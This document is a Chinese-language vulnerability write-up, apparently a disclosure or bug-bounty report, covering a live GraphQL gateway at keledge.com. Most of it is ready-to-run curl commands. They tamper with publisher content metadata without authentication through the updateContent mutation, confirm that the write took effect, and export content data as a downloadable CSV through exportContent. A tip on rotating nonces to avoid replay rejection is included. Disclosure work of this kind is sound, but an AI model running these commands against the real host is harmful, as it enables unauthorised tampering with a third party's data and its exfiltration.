# keledge DCD GraphQL updateContent 非预期篡改 + exportContent/contentListExport 非预期导出

## 前置条件
- 无需任何账号/登录态/有效 token（token 传任意值即可，签名不校验）
- 目标端点：https://dcdgateway.keledge.com/transfer/dcd/php/graphql
- Content-Type: application/x-www-form-urlencoded
- GraphQL introspection 开启，完整 schema 可枚举

## 复现

### 1) mutation updateContent 篡改任意出版社内容元数据（水平越权 + 内容伪造）
```bash
curl -s "https://dcdgateway.keledge.com/transfer/dcd/php/graphql" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode 'operationName=updateContent' \
  --data-urlencode 'query=mutation{updateContent(id:"1145421289867968512",title:"西游记",author:"（明）吴承恩原著",publisher:"吉林出版集团有限责任公司",issueDate:"2009-04-01 00:00:00",coverUrl:"https://ncdn.keledge.com/...",dataFile:{Id:"1145421289972826112"},tags:"__poc_marker_test__")}' \
  --data-urlencode 'variables={}' \
  --data-urlencode 'appid=142' \
  --data-urlencode 'token=x'
```
现象：mutation 返回 {"Success":false,"Code":22,"Description":"用户不存在"}，但随后：
```bash
curl -s "https://dcdgateway.keledge.com/transfer/dcd/php/graphql" \
  --data-urlencode 'operationName=content' \
  --data-urlencode 'query=query{content(id:"1145421289867968512"){Tags}}' \
  --data-urlencode 'token=x'
```
返回 Tags="__poc_marker_test__"（写入已真实生效）。还原：再 updateContent tags:"" 成功。

### 2) mutation exportContent 导出内容数据（数据外泄）
```bash
curl -s "https://dcdgateway.keledge.com/transfer/dcd/php/graphql" \
  --data-urlencode 'operationName=exportContent' \
  --data-urlencode 'query=mutation{exportContent(ids:"1145421289867968512,1145421211933605888"){Url Count}}' \
  --data-urlencode 'token=x'
```
返回 Data.exportContent.Url="https://dcdgateway.keledge.com/export/20261111175806845.csv"
```bash
curl -s "https://dcdgateway.keledge.com/export/20261111175806845.csv" | iconv -f GBK -t UTF-8
```
判据：HTTP 200，GBK 解码后为 "外部编号,ID,标题,出版社,是否上下架 / P00052-01-30084,1145421289867968512,西游记,吉林出版集团有限责任公司,上架"

## 判据
- updateContent：写后 query{content(id){Tags}} 读到写入值（__poc_marker_test__），证明篡改真实生效
- exportContent/contentListExport：返回无需鉴权即可下载的 CSV/XLSX URL，文件含真实内容数据

## 失败常见原因
- Nonce 重复 → Code 13（防重放生效），每个请求换新 Nonce
- id 不存在 / 被占用 → 返回业务错误